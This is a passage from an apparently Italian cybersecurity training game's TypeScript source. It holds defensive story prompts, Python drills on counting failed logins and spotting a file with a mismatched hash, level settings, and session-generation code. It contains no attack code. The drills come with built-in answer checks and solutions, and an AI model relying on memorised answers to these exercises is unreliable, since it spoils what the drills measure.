    `@rook: Il cliente apre una sede nuova e mi chiede quanti dispositivi può collegare su quella rete. Fai il conto prima che compri gli switch.`,
    `@nyx: Prima di una scansione devi sapere quanto è grande la rete. Sbagliare la maschera vuol dire uscire dal perimetro.`,
  ],
  scope: [
    `@nyx: Fermo. Prima di lanciare qualsiasi cosa, controlla il contratto: quell'indirizzo è nel perimetro autorizzato o no? Fuori dal perimetro è reato, anche per sbaglio.`,
    `@rook: Il cliente mi ha dato un elenco di indirizzi "più o meno". Io non lavoro con i più o meno. Verifica.`,
  ],
  spf: [
    `@rook: A un cliente è arrivata una fattura falsa che sembrava spedita dal suo stesso dominio. Controlla se il dominio è protetto dalla falsificazione.`,
    `@nyx: Il phishing parte spesso da un dominio configurato male. Guarda i record pubblici: è tutto consultabile senza toccare i loro server.`,
  ],
  crtsh: [
    `@nyx: Fonti aperte. I certificati sono pubblici, e raccontano quali sottodomini esistono, compresi quelli che l'azienda ha dimenticato di avere.`,
    `@rook: Il cliente giura di avere solo il sito principale. Controlla nei registri pubblici se è vero.`,
  ],
  suid: [
    `@nyx: Controllo di hardening su un server prima che vada in produzione. Cerca un programma con un privilegio che non dovrebbe avere.`,
    `@rook: Un tecnico del cliente "ha sistemato i permessi per far funzionare tutto". Trovami cosa ha lasciato aperto.`,
  ],
  segreto: [
    `@rook: Il cliente sta per pubblicare il codice del suo sito. Prima che lo faccia, controlla che dentro non ci sia rimasta una password.`,
    `@nyx: Le credenziali dimenticate nei file sono tra le cause più comuni di violazione. Cercale tu prima che le trovi un altro.`,
  ],
  'eventi-win': [
    `@nyx: Stanotte tocca ai PC Windows dell'ufficio. Ho esportato il registro di sicurezza: gli Event ID raccontano la storia.`,
    `@rook: La segretaria del cliente dice che il suo computer "si è comportato in modo strano" ieri. Guarda il registro degli eventi.`,
  ],
  bucket: [
    `@rook: Un giornalista ha scritto al cliente dicendo di aver trovato i loro documenti online. Controlla le regole dello storage in cloud.`,
    `@nyx: Nel cloud l'errore più comune non è un attacco: è una casella spuntata male. Trova lo storage aperto al mondo.`,
  ],
};

// ---------------------------------------------------------------- capitolo PY: Python

const GPY: Gen[] = [
  {
    id: 'py-conta',
    dirName: 'pylog',
    make: (c) => {
      const { r, lv } = c;
      const ips = Array.from({ length: 3 + lv * 2 }, () => pubIp(r));
      const top = ips[0];
      const lines: string[] = [];
      let t = r.int(3600, 7000);
      const counts = new Map<string, number>();
      // l'IP "top" ha sempre più KO di tutti gli altri
      for (const ip of ips) counts.set(ip, ip === top ? 9 + lv * 3 : r.int(1, 6 + lv));
      for (const [ip, n] of counts) for (let i = 0; i < n; i++) lines.push(`${ip} KO`);
      for (let i = 0; i < 10 + lv * 6; i++) lines.push(`${r.pick(ips)} OK`);
      const shuffled = r.shuffle(lines).map((l) => `${time((t += r.int(1, 40)))} ${l.split(' ')[0]} esito=${l.split(' ')[1]}`);
      write(c, 'accessi.txt', shuffled.join('\n') + '\n');
      const field = lv === 1 ? 'il secondo campo è l\'IP' : 'l\'IP è uno dei campi: trovalo';
      return {
        title: 'Lo script del turno',
        prompt: `Scrivi uno script Python (o usa \`python3 -c\`) che legge \`${c.dir}/accessi.txt\` e stampa l'IP con più righe \`esito=KO\` (${field}).`,
        hints: ['Counter dal modulo collections, un for sulle righe, un if "esito=KO" in riga.', `python3 -c "from collections import Counter; c = Counter(r.split()[1] for r in open('${c.dir}/accessi.txt') if 'esito=KO' in r); print(c.most_common(1))"`],
        check: (ev) => ev.type === 'python' && ev.ok && ev.out.some((l) => l.includes(top)) && ev.src.includes('accessi.txt'),
        solve: [`python3 -c "from collections import Counter; c = Counter(r.split()[1] for r in open('${c.dir}/accessi.txt') if 'esito=KO' in r); print(c.most_common(1))"`],
      };
    },
  },
  {
    id: 'py-impronte',
    dirName: 'pyhash',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(['kernel.img', 'driver.bin', 'config.ini', 'boot.cfg', 'agent.bin', 'update.pkg', 'modem.fw']).slice(0, 3 + lv);
      const bad = r.pick(files);
      const man: string[] = [];
      for (const f of files) {
        const body = `${f} build ${r.hex(8)}\n`;
        write(c, `file/${f}`, f === bad ? body + `${r.hex(6)}\n` : body);
        man.push(`${sha256(body)}  ${f}`);
      }
      write(c, 'impronte.txt', man.join('\n') + '\n');
      return {
        title: 'L\'impronta che non torna',
        prompt: `In \`${c.dir}/file/\` ci sono ${files.length} file e in \`${c.dir}/impronte.txt\` le loro impronte ufficiali. Con Python (\`hashlib\`) trova il file alterato e invia il suo nome con \`flag\`.`,
        hints: ['Per ogni riga di impronte.txt: atteso, nome = riga.split(); apri il file in "rb" e confronta hashlib.sha256(...).hexdigest().', `Oppure, per verificare: sha256sum ${c.dir}/file/* e confronta.`],
        answer: [bad],
        solve: [`sha256sum ${c.dir}/file/*`, `flag ${bad}`],
      };
    },
  },
];

export const GENERATORS: Record<string, Gen[]> = {
  ch01: G01,
  ch02: G02,
  ch03: G03,
  ch04: G04,
  ch05: G05,
  ch06: G06,
  ch07: G07,
  ch08: G08,
  ch09: G09,
  ch10: G10,
  ch11: G11,
  ch12: G12,
  ch13: G13,
  chPY: GPY,
  chW1: GW1,
  chW2: GW2,
  chW3: GW3,
  chW4: GW4,
  chW5: GW5,
  chW6: GW6,
  chW7: GW7,
  chW8: GW8,
  chW9: GW9,
};

export const LEVELS: Record<Level, { name: string; count: number; hints: 'free' | 'cost' | 'none'; xp: number }> = {
  1: { name: 'Facile', count: 4, hints: 'free', xp: 10 },
  2: { name: 'Medio', count: 6, hints: 'cost', xp: 20 },
  3: { name: 'Difficile', count: 8, hints: 'none', xp: 30 },
};

/** Genera una sessione di sfide per i capitoli scelti, scrivendo i dati nel deck. */
export function generateSession(sh: Shell, chapters: string[], level: Level, seed: number, allowed?: (chapter: string, genId: string, lv: Level) => boolean, opts: { count?: number; repairs?: boolean } = {}): Drill[] {
  const r = makeRng(seed);
  const source = (ch: string) => (opts.repairs ? (ch === 'rip' ? REPAIRS : []) : (GENERATORS[ch] ?? []));
  const pool = chapters.flatMap((ch) => source(ch).filter((g) => !allowed || allowed(ch, g.id, level)).map((g) => ({ ch, g })));
  if (!pool.length) return [];
  const order: { ch: string; g: Gen }[] = [];
  const count = opts.count ?? LEVELS[level].count;
  while (order.length < count) order.push(...r.shuffle(pool));
  return order.slice(0, count).map(({ ch, g }, i) => {
    const ctx: Ctx = { sh, r, lv: level, dir: `sim/${i + 1}-${g.dirName}` };
    const tales = STORIES[g.id] ?? [];
    const story = tales.length ? tales[Math.abs(seed + i * 7) % tales.length] : undefined;
    return { chapter: ch, gid: g.id, story, ...g.make(ctx) };
  });
}

export function normalizeDrillAnswer(s: string): string {
  return s.trim().toLowerCase().replace(/\s+/g, ' ');
}
